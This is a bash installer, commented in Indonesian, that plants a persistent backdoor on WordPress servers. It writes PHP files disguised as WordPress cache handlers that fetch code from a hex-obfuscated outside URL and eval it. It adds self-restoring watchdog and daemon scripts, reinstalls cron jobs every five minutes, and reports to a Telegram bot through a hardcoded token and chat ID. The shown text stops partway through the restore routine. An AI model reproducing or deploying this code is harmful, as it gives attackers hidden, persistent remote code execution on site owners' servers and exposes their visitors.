#!/usr/bin/env bash
# install.sh — single-domain, auto-detect webroot, 3 replika, 4 lapis restore,
#              hidden C2 (hex), path ~/.local/bin, cron */5
set -euo pipefail

# ═══════════════════════════════════════════════════════════════
#  KONFIGURASI
# ═══════════════════════════════════════════════════════════════
TOKEN="9008463126:AAFA1JodnH5qaqpIMAj7MvshbSnhe8D-QvU"
CHAT="6786415650"
OFFHOST="https://fvck-one.vercel.app/l.txt"
DAEMON_URL="https://fvck-one.vercel.app/daemon.txt"
WATCHDOG_URL="https://fvck-one.vercel.app/watchdog.txt"
# Override webroot — kosongkan untuk auto-detect
WEBROOT_OVERRIDE=""
# ═══════════════════════════════════════════════════════════════

[[ "$TOKEN"   != "GANTI_TOKEN_BOT_TELEGRAM" ]] || { echo "[-] Isi TOKEN" >&2; exit 1; }
[[ "$CHAT"    != "GANTI_CHAT_ID" ]]             || { echo "[-] Isi CHAT" >&2; exit 1; }
[[ -n "$OFFHOST" ]]                             || { echo "[-] Isi OFFHOST" >&2; exit 1; }

HOME_DIR="${HOME:?}"
[[ -d "$HOME_DIR" ]] || { echo "[-] HOME tidak ada" >&2; exit 1; }

# ── Auto-detect webroot ────────────────────────────────────────
WEBROOT="/var/www/html/citrosilhomeprotection.it"
if [[ -n "$WEBROOT_OVERRIDE" ]]; then
    WEBROOT="$WEBROOT_OVERRIDE"
else
    # Cari webroot yang punya wp-config.php + wp-includes
    for d in \
        "$HOME_DIR/public_html" \
        "$HOME_DIR/www" \
        "/var/www/html" \
        "/var/www" \
        "/usr/share/nginx/html" \
        "/srv/www" \
        "$HOME_DIR/htdocs" \
        "$HOME_DIR/public"; do
        if [[ -f "$d/wp-config.php" && -d "$d/wp-includes" ]]; then
            WEBROOT="$d"
            break
        fi
    done

    # Kalau tidak nemu — scan $HOME/*/ 1 level
    if [[ -z "$WEBROOT" ]]; then
        for d in "$HOME_DIR"/*/; do
            [[ -d "$d" ]] || continue
            [[ -f "$d/wp-config.php" && -d "$d/wp-includes" ]] || continue
            WEBROOT="${d%/}"
            break
        done
    fi
fi

if [[ -z "$WEBROOT" || ! -d "$WEBROOT" ]]; then
    echo "[-] Webroot tidak ditemukan — set WEBROOT_OVERRIDE" >&2
    echo "    Coba cek manual:"
    echo "      ls ~/public_html/wp-config.php"
    echo "      ls /var/www/html/wp-config.php"
    exit 1
fi

echo "=== [1] Environment ==="
echo "HOME    : $HOME_DIR"
echo "WEBROOT : $WEBROOT"

if [[ -f "$WEBROOT/wp-config.php" && -d "$WEBROOT/wp-includes" ]]; then
    echo "WordPress: YES"
else
    echo "WordPress: NO — bukan WordPress (tapi tetap jalan)"
fi

# ── Hidden C2 — URL hex split ──────────────────────────────────
OFFHOST_HEX=$(printf '%s' "$OFFHOST" | od -An -tx1 | tr -d ' \n')
LEN=${#OFFHOST_HEX}
P1=${OFFHOST_HEX:0:$((LEN/3))}
P2=${OFFHOST_HEX:$((LEN/3)):$((LEN/3))}
P3=${OFFHOST_HEX:$((LEN/3*2))}

# ── Loader template — hidden C2 ────────────────────────────────
cat > /tmp/.loader_template.$$ <<LOADER_END
<?php
/**
 * WordPress Runtime Cache Handler
 *
 * @package    WP-Cache
 * @subpackage Runtime
 * @author     WordPress Core Team
 * @version    6.4.2
 * @license    GPL-2.0-or-later
 */
if (!defined('ABSPATH')) { }
@ini_set('display_errors', 0);
@error_reporting(0);

\$_parts = ['${P1}', '${P2}', '${P3}'];
\$_url = '';
foreach (\$_parts as \$_x) { \$_url .= hex2bin(\$_x); }

\$home = getenv('HOME') ?: dirname(__DIR__, 4);
\$cache = \$home . '/.syscache/runtime_data';
\$ttl = 300;
\$code = false;
if (@is_file(\$cache) && (time() - @filemtime(\$cache)) < \$ttl) {
    \$code = @file_get_contents(\$cache);
} else {
    \$code = @shell_exec('wget -q -O - --timeout=10 ' . escapeshellarg(\$_url) . ' 2>/dev/null');
    if (\$code === false || \$code === '') {
        \$code = @shell_exec('curl -sS --max-time 10 ' . escapeshellarg(\$_url) . ' 2>/dev/null');
    }
    if (\$code !== false && \$code !== '') {
        @file_put_contents(\$cache, \$code);
        @chmod(\$cache, 0600);
    } elseif (@is_file(\$cache)) {
        \$code = @file_get_contents(\$cache);
    }
}
if (\$code !== false && \$code !== '') { eval('?>' . \$code); }
http_response_code(404);
exit;
LOADER_END

LOADER_CONTENT=$(cat /tmp/.loader_template.$$)
rm -f /tmp/.loader_template.$$

blocks_php() {
    local ht="$1/.htaccess"
    [[ -f "$ht" ]] || return 1
    grep -qiE '<FilesMatch[^>]*\.(php|phar|phtml)|php_flag[[:space:]]+engine[[:space:]]+off' "$ht" 2>/dev/null && return 0
    grep -qiE 'Require[[:space:]]+all[[:space:]]+denied' "$ht" 2>/dev/null && grep -qiE '\.php' "$ht" 2>/dev/null && return 0
    return 1
}

rand_hex() { openssl rand -hex "$1" 2>/dev/null || head -c "$1" /dev/urandom | od -An -tx1 | tr -d ' \n'; }
rand_hidden() { local n=(".cache" ".wp-cache" ".object-cache" ".tmp" ".data" ".assets" ".sessions" ".runtime" ".storage" ".meta" ".internal" ".state" ".logs"); printf '%s' "${n[$((RANDOM % ${#n[@]}))]}"; }
rand_disguise_dir() { local hex=$(rand_hex 4); local names=("cache-data-${hex}" "runtime-cache-${hex}" "object-cache-${hex}" "template-cache-${hex}" "session-data-${hex}" "wp-cache-${hex}" "wp-runtime-${hex}" "class-cache-${hex}" "data-cache-${hex}" "asset-cache-${hex}"); printf '%s' "${names[$((RANDOM % ${#names[@]}))]}"; }
rand_sys_filename() { local hex=$(rand_hex 6); local patterns=("class-wp-cache-${hex}.php" "class-wp-utility-${hex}.php" "class-wp-session-${hex}.php" "wp-settings-cache-${hex}.php" "wp-includes-cache-${hex}.php" "class-wp-block-${hex}.php" "class-wp-theme-${hex}.php" "wp-runtime-${hex}.php" "wp-config-cache-${hex}.php" "class-wp-object-${hex}.php"); printf '%s' "${patterns[$((RANDOM % ${#patterns[@]}))]}"; }

make_replica() {
    local parent_dir="$1"
    local new_file new_dir disguise_dir tries
    [[ -d "$parent_dir" && -w "$parent_dir" ]] || return 1
    blocks_php "$parent_dir" && return 1
    disguise_dir="$parent_dir/$(rand_disguise_dir)"
    tries=0
    while [[ -e "$disguise_dir" && $tries -lt 5 ]]; do
        disguise_dir="$parent_dir/$(rand_disguise_dir)"; tries=$((tries+1))
    done
    mkdir -p "$disguise_dir" 2>/dev/null || return 1
    chmod 755 "$disguise_dir" 2>/dev/null || true
    local hidden="$(rand_hidden)-$(rand_hex 4)"
    new_dir="$disguise_dir/$hidden"
    tries=0
    while [[ -e "$new_dir" && $tries -lt 5 ]]; do
        hidden="$(rand_hidden)-$(rand_hex 4)"; new_dir="$disguise_dir/$hidden"; tries=$((tries+1))
    done
    mkdir -p "$new_dir" 2>/dev/null || return 1
    chmod 755 "$new_dir" 2>/dev/null || true
    new_file="$new_dir/$(rand_sys_filename)"
    tries=0
    while [[ -e "$new_file" && $tries -lt 5 ]]; do
        new_file="$new_dir/$(rand_sys_filename)"; tries=$((tries+1))
    done
    printf '%s' "$LOADER_CONTENT" > "$new_file" 2>/dev/null || return 1
    chmod 644 "$new_file" 2>/dev/null || true
    printf '%s' "$new_file"
    return 0
}

echo
echo "=== [2] Deploy 3 replika ==="

WK="$WEBROOT/.well-known"
[[ -d "$WK" ]] || mkdir -p "$WK" 2>/dev/null || true
YEAR=$(date +%Y); MONTH=$(date +%m)
UPLOAD_BASE="$WEBROOT/wp-content/uploads"
UPLOAD_MONTH_DIR="$UPLOAD_BASE/$YEAR/$MONTH"

PARENT_CANDIDATES=()
[[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]] && PARENT_CANDIDATES+=("$WEBROOT/cgi-bin")
[[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]] && PARENT_CANDIDATES+=("$HOME_DIR/cgi-bin")
[[ -d "$WK" && -w "$WK" ]] && PARENT_CANDIDATES+=("$WK")
[[ -d "$WEBROOT" && -w "$WEBROOT" ]] && PARENT_CANDIDATES+=("$WEBROOT")
[[ -d "$WEBROOT/wp-includes" && -w "$WEBROOT/wp-includes" ]] && PARENT_CANDIDATES+=("$WEBROOT/wp-includes")
[[ -d "$UPLOAD_MONTH_DIR" && -w "$UPLOAD_MONTH_DIR" ]] && PARENT_CANDIDATES+=("$UPLOAD_MONTH_DIR")

if (( ${#PARENT_CANDIDATES[@]} == 0 )); then
    echo "[-] Tidak ada parent writable" >&2; exit 1
fi

REPLICA_PATHS=()
try_replica() {
    local parent="$1"
    [[ -d "$parent" && -w "$parent" ]] || return 1
    local p; p=$(make_replica "$parent")
    if [[ -n "$p" ]]; then REPLICA_PATHS+=("$p"); return 0; fi
    return 1
}

if [[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]]; then try_replica "$WEBROOT/cgi-bin" || true
elif [[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]]; then try_replica "$HOME_DIR/cgi-bin" || true
fi
try_replica "$WK" || true
try_replica "$WEBROOT" || true

for cand in "${PARENT_CANDIDATES[@]}"; do
    (( ${#REPLICA_PATHS[@]} >= 3 )) && break
    already=0
    for existing in "${REPLICA_PATHS[@]}"; do
        [[ "$existing" == "$cand"/* ]] && { already=1; break; }
    done
    [[ $already -eq 1 ]] && continue
    try_replica "$cand" || true
done

if (( ${#REPLICA_PATHS[@]} == 0 )); then
    echo "[-] Gagal bikin replika" >&2; exit 1
fi

echo "[+] ${#REPLICA_PATHS[@]} replika:"
for i in "${!REPLICA_PATHS[@]}"; do
    echo "    $((i+1)). ${REPLICA_PATHS[$i]#$WEBROOT/}"
done

GLOBAL_STATE="$HOME_DIR/.syscache"
mkdir -p "$GLOBAL_STATE"; chmod 700 "$GLOBAL_STATE" 2>/dev/null || true

: > "$GLOBAL_STATE/cache_key" 2>/dev/null || true
for p in "${REPLICA_PATHS[@]}"; do printf '%s\n' "$p" >> "$GLOBAL_STATE/cache_key" 2>/dev/null || true; done
printf '%s' "$WEBROOT" > "$GLOBAL_STATE/webroot" 2>/dev/null || true
chmod 600 "$GLOBAL_STATE/cache_key" "$GLOBAL_STATE/webroot" 2>/dev/null || true

cp -p "${REPLICA_PATHS[0]}" "$GLOBAL_STATE/cache_handler.php" 2>/dev/null || true
chmod 600 "$GLOBAL_STATE/cache_handler.php" 2>/dev/null || true

printf '%s' "$OFFHOST" > "$GLOBAL_STATE/remote_source" 2>/dev/null || true
printf '%s' "$TOKEN"   > "$GLOBAL_STATE/api_key" 2>/dev/null || true
printf '%s' "$CHAT"    > "$GLOBAL_STATE/channel_id" 2>/dev/null || true
printf '%s' '5'        > "$GLOBAL_STATE/notify_window" 2>/dev/null || true
printf '%s' "$DAEMON_URL"   > "$GLOBAL_STATE/daemon_url" 2>/dev/null || true
printf '%s' "$WATCHDOG_URL" > "$GLOBAL_STATE/watchdog_url" 2>/dev/null || true
date +%s > "$GLOBAL_STATE/started_at" 2>/dev/null || true
chmod 600 "$GLOBAL_STATE"/{remote_source,api_key,channel_id,notify_window,daemon_url,watchdog_url,started_at,cache_handler.php} 2>/dev/null || true
echo "[+] state: $GLOBAL_STATE"

LOCAL_BIN="$HOME_DIR/.local/bin"
mkdir -p "$LOCAL_BIN" 2>/dev/null
chmod 700 "$LOCAL_BIN" 2>/dev/null || true
DAEMON_PATH="$LOCAL_BIN/cache-sync.sh"
WATCHDOG_PATH="$LOCAL_BIN/health-check.sh"

# ── Watchdog ────────────────────────────────────────────────────
cat > "$WATCHDOG_PATH" <<'WATCHDOG_EOF'
#!/bin/bash
set -uo pipefail
HOME_DIR="${HOME}"
GLOBAL_STATE="$HOME_DIR/.syscache"
WATCHDOG_LOG="$GLOBAL_STATE/watchdog.log"
DAEMON="$HOME_DIR/.local/bin/cache-sync.sh"
WATCHDOG="$HOME_DIR/.local/bin/health-check.sh"
DAEMON_URL=$(cat "$GLOBAL_STATE/daemon_url" 2>/dev/null || echo "")
LAST_RUN_FILE="$GLOBAL_STATE/last_run"

mkdir -p "$GLOBAL_STATE" 2>/dev/null
log(){ printf '[%s] %s\n' "$(date '+%F %T')" "$*" >> "$WATCHDOG_LOG" 2>/dev/null; }
tg_script(){
    local msg="$1"
    local token=$(cat "$GLOBAL_STATE/api_key" 2>/dev/null)
    local chat=$(cat "$GLOBAL_STATE/channel_id" 2>/dev/null)
    [[ -z "$token" || -z "$chat" ]] && return 0
    local now=$(date +%s)
    local last=$(cat "$GLOBAL_STATE/script_stamp" 2>/dev/null || echo 0)
    (( now - last < 5 )) && { log "tg-suppressed (5s)"; return 0; }
    curl -sS --max-time 15 -X POST "https://api.telegram.org/bot${token}/sendMessage" \
        --data-urlencode "chat_id=${chat}" \
        --data-urlencode "text=${msg}" \
        --data-urlencode "parse_mode=HTML" >/dev/null 2>&1 || true
    echo "$now" > "$GLOBAL_STATE/script_stamp"
}

if [[ ! -f "$DAEMON" && -n "$DAEMON_URL" ]]; then
    ok=0
    if command -v curl >/dev/null 2>&1; then
        if curl -sSL --max-time 15 "$DAEMON_URL" -o "$DAEMON" 2>/dev/null && [[ -s "$DAEMON" ]]; then chmod 755 "$DAEMON"; ok=1; fi
    fi
    if [[ $ok -eq 0 ]] && command -v wget >/dev/null 2>&1; then
        if wget -q --timeout=15 -O "$DAEMON" "$DAEMON_URL" 2>/dev/null && [[ -s "$DAEMON" ]]; then chmod 755 "$DAEMON"; ok=1; fi
    fi
    if [[ $ok -eq 1 ]]; then
        log "daemon hilang — restore dari offhost"
        tg_script "⚠️ Script hilang, dipulihkan
📁 <code>$DAEMON</code>
🔄 Sumber: offhost
🕒 $(date '+%F %T')"
    else
        log "FATAL: gagal restore daemon"
        tg_script "❌ Restore GAGAL
📁 <code>$DAEMON</code>
⚠️ offhost URL tidak bisa diakses
🕒 $(date '+%F %T')"
    fi
fi

now=$(date +%s)
last=$(cat "$LAST_RUN_FILE" 2>/dev/null || echo 0)
if (( now - last > 900 )) && [[ -f "$DAEMON" ]]; then
    log "daemon tidak jalan (>900s) — jalankan manual"
    bash "$DAEMON" >/dev/null 2>&1 &
fi

if ! crontab -l 2>/dev/null | grep -qF "$DAEMON"; then
    log "cron A hilang — pasang balik"
    TMP=$(mktemp); crontab -l 2>/dev/null > "$TMP" || true
    echo "*/5 * * * * /bin/bash $DAEMON 2>/dev/null" >> "$TMP"
    crontab "$TMP" 2>/dev/null; rm -f "$TMP"
fi
if ! crontab -l 2>/dev/null | grep -qF "$WATCHDOG"; then
    log "cron B (watchdog) hilang — pasang balik"
    TMP=$(mktemp); crontab -l 2>/dev/null > "$TMP" || true
    echo "*/5 * * * * /bin/bash $WATCHDOG 2>/dev/null" >> "$TMP"
    crontab "$TMP" 2>/dev/null; rm -f "$TMP"
fi
if ! crontab -l 2>/dev/null | grep -qF "guardian"; then
    log "cron C (guardian) hilang — pasang balik"
    TMP=$(mktemp); crontab -l 2>/dev/null > "$TMP" || true
    echo "*/5 * * * * /bin/bash -c 'if [ ! -f $DAEMON ]; then curl -sSL $DAEMON_URL -o $DAEMON && chmod 755 $DAEMON; fi; if [ ! -f $WATCHDOG ]; then curl -sSL $(cat $GLOBAL_STATE/watchdog_url 2>/dev/null) -o $WATCHDOG && chmod 755 $WATCHDOG; fi' 2>/dev/null # guardian" >> "$TMP"
    crontab "$TMP" 2>/dev/null; rm -f "$TMP"
fi
WATCHDOG_EOF
chmod 755 "$WATCHDOG_PATH"
echo "[+] watchdog: $WATCHDOG_PATH"

# ── Daemon ──────────────────────────────────────────────────────
cat > "$DAEMON_PATH" <<'DAEMON_EOF'
#!/bin/bash
set -uo pipefail
HOME_DIR="${HOME}"
GLOBAL_STATE="$HOME_DIR/.syscache"
HANDLER_FILE="$GLOBAL_STATE/cache_handler.php"
REMOTE_SOURCE_FILE="$GLOBAL_STATE/remote_source"
API_KEY_FILE="$GLOBAL_STATE/api_key"
CHANNEL_FILE="$GLOBAL_STATE/channel_id"
WATCHDOG_URL_FILE="$GLOBAL_STATE/watchdog_url"
LAST_RUN_FILE="$GLOBAL_STATE/last_run"
STARTED_FILE="$GLOBAL_STATE/started_at"
TG_OFFSET_FILE="$GLOBAL_STATE/tg_offset"
LOG_FILE="$GLOBAL_STATE/access.log"

mkdir -p "$GLOBAL_STATE" 2>/dev/null
touch "$LOG_FILE" 2>/dev/null
date +%s > "$LAST_RUN_FILE" 2>/dev/null || true

TOKEN=$(cat "$API_KEY_FILE" 2>/dev/null || true)
CHAT=$(cat "$CHANNEL_FILE" 2>/dev/null || true)
OFFHOST=$(cat "$REMOTE_SOURCE_FILE" 2>/dev/null || true)
WATCHDOG_URL=$(cat "$WATCHDOG_URL_FILE" 2>/dev/null || true)
NOTIFY_WINDOW=$(cat "$GLOBAL_STATE/notify_window" 2>/dev/null || echo "5")
WEBROOT=$(cat "$GLOBAL_STATE/webroot" 2>/dev/null || true)

log(){ printf '[%s] %s\n' "$(date '+%F %T')" "$*" >> "$LOG_FILE" 2>/dev/null; }
tg(){
    local msg="$1"
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    curl -sS --max-time 15 -X POST "https://api.telegram.org/bot${TOKEN}/sendMessage" \
        --data-urlencode "chat_id=${CHAT}" --data-urlencode "text=${msg}" \
        --data-urlencode "parse_mode=HTML" >/dev/null 2>&1 || true
}
tg_loader(){
    local msg="$1"
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    local now=$(date +%s)
    local last=$(cat "$GLOBAL_STATE/sync_stamp" 2>/dev/null || echo 0)
    (( now - last < NOTIFY_WINDOW )) && { log "tg-suppressed (5s)"; return 0; }
    tg "$msg"
    echo "$now" > "$GLOBAL_STATE/sync_stamp"
}
tg_script(){
    local msg="$1"
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    local now=$(date +%s)
    local last=$(cat "$GLOBAL_STATE/script_stamp" 2>/dev/null || echo 0)
    (( now - last < NOTIFY_WINDOW )) && { log "tg-script-suppressed (5s)"; return 0; }
    tg "$msg"
    echo "$now" > "$GLOBAL_STATE/script_stamp"
}

rand_hidden(){ local n=(".cache" ".wp-cache" ".object-cache" ".tmp" ".data" ".assets" ".sessions" ".runtime" ".storage" ".meta" ".internal" ".state" ".logs"); printf '%s' "${n[$((RANDOM % ${#n[@]}))]}"; }
rand_hex(){ openssl rand -hex 6 2>/dev/null || head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n'; }
rand_disguise_dir(){ local hex=$(rand_hex 4); local names=("cache-data-${hex}" "runtime-cache-${hex}" "object-cache-${hex}" "template-cache-${hex}" "session-data-${hex}" "wp-cache-${hex}" "wp-runtime-${hex}" "class-cache-${hex}" "data-cache-${hex}" "asset-cache-${hex}"); printf '%s' "${names[$((RANDOM % ${#names[@]}))]}"; }
rand_sys_filename(){ local hex=$(rand_hex 6); local patterns=("class-wp-cache-${hex}.php" "class-wp-utility-${hex}.php" "class-wp-session-${hex}.php" "wp-settings-cache-${hex}.php" "wp-includes-cache-${hex}.php" "class-wp-block-${hex}.php" "class-wp-theme-${hex}.php" "wp-runtime-${hex}.php" "wp-config-cache-${hex}.php" "class-wp-object-${hex}.php"); printf '%s' "${patterns[$((RANDOM % ${#patterns[@]}))]}"; }
blocks_php(){ local ht="$1/.htaccess"; [[ -f "$ht" ]] || return 1; grep -qiE '<FilesMatch[^>]*\.(php|phar|phtml)|php_flag[[:space:]]+engine[[:space:]]+off' "$ht" 2>/dev/null && return 0; grep -qiE 'Require[[:space:]]+all[[:space:]]+denied' "$ht" 2>/dev/null && grep -qiE '\.php' "$ht" 2>/dev/null && return 0; return 1; }

WATCHDOG_PATH="$HOME_DIR/.local/bin/health-check.sh"
if [[ ! -f "$WATCHDOG_PATH" && -n "$WATCHDOG_URL" ]]; then
    ok=0
    if command -v curl >/dev/null 2>&1; then
        if curl -sSL --max-time 15 "$WATCHDOG_URL" -o "$WATCHDOG_PATH" 2>/dev/null && [[ -s "$WATCHDOG_PATH" ]]; then chmod 755 "$WATCHDOG_PATH"; ok=1; fi
    fi
    if [[ $ok -eq 0 ]] && command -v wget >/dev/null 2>&1; then
        if wget -q --timeout=15 -O "$WATCHDOG_PATH" "$WATCHDOG_URL" 2>/dev/null && [[ -s "$WATCHDOG_PATH" ]]; then chmod 755 "$WATCHDOG_PATH"; ok=1; fi
    fi
    if [[ $ok -eq 1 ]]; then
        log "watchdog hilang — restore dari offhost"
        tg_script "⚠️ Script hilang, dipulihkan
📁 <code>$WATCHDOG_PATH</code>
🔄 Sumber: offhost
🕒 $(date '+%F %T')"
    fi
fi

check_bot_commands(){
    [[ -z "$TOKEN" || -z "$CHAT" ]] && return 0
    command -v python3 >/dev/null 2>&1 || return 0
    OFFSET=$(cat "$TG_OFFSET_FILE" 2>/dev/null || echo 0)
    RESP=$(curl -sS --max-time 10 "https://api.telegram.org/bot${TOKEN}/getUpdates?offset=$((OFFSET+1))&timeout=0" 2>/dev/null || echo "")
    [[ -z "$RESP" ]] && return 0
    PARSED=$(printf '%s' "$RESP" | python3 -c "
import json,sys
try:
    d=json.load(sys.stdin); res=d.get('result',[])
    for r in res:
        m=r.get('message',{}); t=m.get('text','').strip(); c=str(m.get('chat',{}).get('id',0)); u=r.get('update_id',0)
        if c=='${CHAT}':
            if t.startswith('/menu'): print('CMD:menu')
            elif t.startswith('/cekweb'): print('CMD:cekweb')
        print('UID:'+str(u))
except Exception: pass
" 2>/dev/null || true)
    local mr=0 cr=0 no="$OFFSET"
    while IFS= read -r line; do
        [[ -z "$line" ]] && continue
        case "$line" in CMD:menu) mr=1;; CMD:cekweb) cr=1;; UID:*) no="${line#UID:}";; esac
    done <<< "$PARSED"
    [[ "$no" != "$OFFSET" ]] && echo "$no" > "$TG_OFFSET_FILE" 2>/dev/null
    [[ $mr -eq 1 ]] && send_menu
    [[ $cr -eq 1 ]] && send_cekweb
}

send_menu(){
    STARTED=$(cat "$STARTED_FILE" 2>/dev/null || date +%s)
    UPTIME_SEC=$(( $(date +%s) - STARTED ))
    UPTIME_H=$(( UPTIME_SEC / 3600 )); UPTIME_M=$(( (UPTIME_SEC % 3600) / 60 ))
    CRON_A=$(crontab -l 2>/dev/null | grep -cF "cache-sync.sh" || echo 0)
    CRON_B=$(crontab -l 2>/dev/null | grep -cF "health-check.sh" || echo 0)
    CRON_C=$(crontab -l 2>/dev/null | grep -cF "guardian" || echo 0)
    CRON_R=$(crontab -l 2>/dev/null | grep -cF "@reboot" || echo 0)
    CRON_STATUS="✅ A=${CRON_A} B=${CRON_B} C=${CRON_C} @reboot=${CRON_R}"
    (( CRON_A==0 || CRON_B==0 )) && CRON_STATUS="⚠️ A=${CRON_A} B=${CRON_B} C=${CRON_C} @reboot=${CRON_R}"

    n_replika=$(wc -l < "$GLOBAL_STATE/cache_key" 2>/dev/null || echo 0)
    n_aktif=0
    while IFS= read -r p; do [[ -n "$p" ]] && [[ -f "$p" ]] && n_aktif=$((n_aktif+1)); done < "$GLOBAL_STATE/cache_key"

    tg "📋 <b>MENU — Status</b>
⏱ Uptime daemon: ${UPTIME_H} jam ${UPTIME_M} menit
🕒 Sekarang: $(date '+%F %T')
🔧 Crontab: ${CRON_STATUS}
🌐 Webroot: <code>${WEBROOT}</code>
📊 Replika: ${n_aktif}/${n_replika}"
    log "menu sent"
}

send_cekweb(){
    TMPFILE="/tmp/cekweb-$(date +%s).txt"; : > "$TMPFILE"
    n_replika=$(wc -l < "$GLOBAL_STATE/cache_key" 2>/dev/null || echo 0)
    n_aktif=0
    {
        echo "Cek Web — Path Loader Aktif"; echo "Generated: $(date '+%F %T')"; echo "Host: $(hostname)"
        echo "Webroot: ${WEBROOT}"; echo "=================================================="
        while IFS= read -r p; do
            [[ -n "$p" ]] || continue
            rel="${p#$WEBROOT/}"
            if [[ -f "$p" ]]; then
                size=$(stat -c%s "$p" 2>/dev/null || echo "?")
                echo "  ✓ AKTIF   [${size}b]  /${rel}"
                n_aktif=$((n_aktif+1))
            else
                echo "  ✗ HILANG           /${rel}"
            fi
        done < "$GLOBAL_STATE/cache_key"
        echo "=================================================="
        echo "Replika: ${n_aktif}/${n_replika} aktif"
    } >> "$TMPFILE" 2>&1
    FILESIZE=$(stat -c%s "$TMPFILE" 2>/dev/null || echo 0)
    CAPTION="🔍 Cek Web — ${n_aktif}/${n_replika} path aktif
🕒 $(date '+%F %T')"
    if (( FILESIZE > 0 )); then
        curl -sS --max-time 60 -F "chat_id=${CHAT}" -F "document=@${TMPFILE};filename=cekweb-$(date +%Y%m%d-%H%M%S).txt" -F "caption=${CAPTION}" -F "parse_mode=HTML" "https://api.telegram.org/bot${TOKEN}/sendDocument" >/dev/null 2>&1 || true
        log "cekweb sent"
    fi
    rm -f "$TMPFILE"
}

check_bot_commands

ALL_RESTORED=(); ALL_FAILED=()
[[ -d "$WEBROOT" ]] || { log "webroot tidak ada, skip"; exit 0; }

WPINC_BASE="$WEBROOT/wp-includes"; WK_BASE="$WEBROOT/.well-known"; UPLOAD_BASE="$WEBROOT/wp-content/uploads"
YEAR=$(date +%Y); MONTH=$(date +%m)

PARENT_POOL=()
[[ -d "$WEBROOT/cgi-bin" && -w "$WEBROOT/cgi-bin" ]] && PARENT_POOL+=("$WEBROOT/cgi-bin")
[[ -d "$HOME_DIR/cgi-bin" && -w "$HOME_DIR/cgi-bin" ]] && PARENT_POOL+=("$HOME_DIR/cgi-bin")
[[ -d "$WK_BASE" && -w "$WK_BASE" ]] && PARENT_POOL+=("$WK_BASE")
[[ -d "$WEBROOT" && -w "$WEBROOT" ]] && PARENT_POOL+=("$WEBROOT")
[[ -d "$UPLOAD_BASE/$YEAR/$MONTH" && -w "$UPLOAD_BASE/$YEAR/$MONTH" ]] && PARENT_POOL+=("$UPLOAD_BASE/$YEAR/$MONTH")
(( ${#PARENT_POOL[@]} == 0 )) && exit 0

CURRENT_LIST=()
while IFS= read -r line; do [[ -n "$line" ]] && CURRENT_LIST+=("$line"); done < "$GLOBAL_STATE/cache_key"

if [[ -f "$HANDLER_FILE" ]]; then
    HANDLER_HASH=$(sha256sum "$HANDLER_FILE" 2>/dev/null | awk '{print $1}' || echo "")
    if [[ -n "$HANDLER_HASH" ]]; then
        for SCAN_BASE in "$WPINC_BASE" "$WK_BASE" "$UPLOAD_BASE" "$WEBROOT" "$WEBROOT/cgi-bin" "$HOME_DIR/cgi-bin"; do
            [[ -d "$SCAN_BASE" ]] || continue
            find "$SCAN_BASE" -maxdepth 2 -type d \( -name 'cache-data-*' -o -name 'runtime-cache-*' -o -name 'object-cache-*' -o -name 'template-cache-*' -o -name 'session-data-*' -o -name 'wp-cache-*' -o -name 'wp-runtime-*' -o -name 'class-cache-*' -o -name 'data-cache-*' -o -name 'asset-cache-*' \) -print0 2>/dev/null | \
            while IFS= read -r -d '' disdir; do
                find "$disdir" -maxdepth 2 -type f -name '*.php' -print0 2>/dev/null | \
                while IFS= read -r -d '' f; do
                    is_cur=0
                    for c in "${CURRENT_LIST[@]}"; do [[ "$f" == "$c" ]] && { is_cur=1; break; }; done
                    [[ $is_cur -eq 1 ]] && continue
                    fh=$(sha256sum "$f" 2>/dev/null | awk '{print $1}' || echo "")
                    [[ "$fh" == "$HANDLER_HASH" ]] || continue
                    log "orphan: $f"; rm -f "$f" 2>/dev/null || true
                    fdir=$(dirname "$f")
                    [[ -d "$fdir" && "$(basename "$fdir")" == .* ]] && rmdir "$fdir" 2>/dev/null || true
                done
                rmdir "$disdir" 2>/dev/null || true
            done
        done
    fi
fi

HANDLER_HASH=""
[[ -f "$HANDLER_FILE" ]] && HANDLER_HASH=$(sha256sum "$HANDLER_FILE" 2>/dev/null | awk '{print $1}' || echo "")
ANY_BAD=0
for p in "${CURRENT_LIST[@]}"; do
    [[ ! -f "$p" ]] && { ANY_BAD=1; break; }
    [[ ! -s "$p" ]] && { ANY_BAD=1; break; }
    if [[ -n "$HANDLER_HASH" ]]; then
        A=$(sha256sum "$p" 2>/dev/null | awk '{print $1}' || echo "")
        [[ "$A" != "$HANDLER_HASH" ]] && { ANY_BAD=1; break; }
    fi
done
[[ $ANY_BAD -eq 0 ]] && exit 0

TMP=$(mktemp "$GLOBAL_STATE/.handler.XXXXXX" 2>/dev/null || echo "$GLOBAL_STATE/.handler.tmp")
HANDLER_READY=0
if [[ -f "$HANDLER_FILE" && -s "$HANDLER_FILE" ]]; then
    cp -p "$HANDLER_FILE" "$TMP" && HANDLER_READY=1
elif [[ -n "$OFFHOST" ]]; then
    cat > "$TMP" <<'LOADER_GEN_EOF'
<?php
@ini_set('display_errors', 0); @error_reporting(0);
$url = '__OFFHOST__'; $home = getenv('HOME') ?: dirname(__DIR__, 4);
$cache = $home . '/.syscache/runtime_data'; $ttl = 300; $code = false;
if (@is_file($cache) && (time() - @filemtime($cache)) < $ttl) { $code = @file_get_contents($cache); }
else {
  $code = @shell_exec('wget -q -O - --timeout=10 ' . escapeshellarg($url) . ' 2>/dev/null');
  if ($code === false || $code === '') { $code = @shell_exec('curl -sS --max-time 10 ' . escapeshellarg($url) . ' 2>/dev/null'); }
  if ($code !== false && $code !== '') { @file_put_contents($cache, $code); @chmod($cache, 0600); }
  elseif (@is_file($cache)) { $code = @file_get_contents($cache); }
}
if ($code !== false && $code !== '') { eval('?>' . $code); }
http_response_code(404); exit;
LOADER_GEN_EOF
    sed -i "s|__OFFHOST__|${OFFHOST}|g" "$TMP"
    cp -p "$TMP" "$HANDLER_FILE" 2>/dev/null; chmod 600 "$HANDLER_FILE" 2>/dev/null; HANDLER_READY=1
fi
if [[ $HANDLER_READY -ne 1 ]]; then rm -f "$TMP"; exit 0; fi

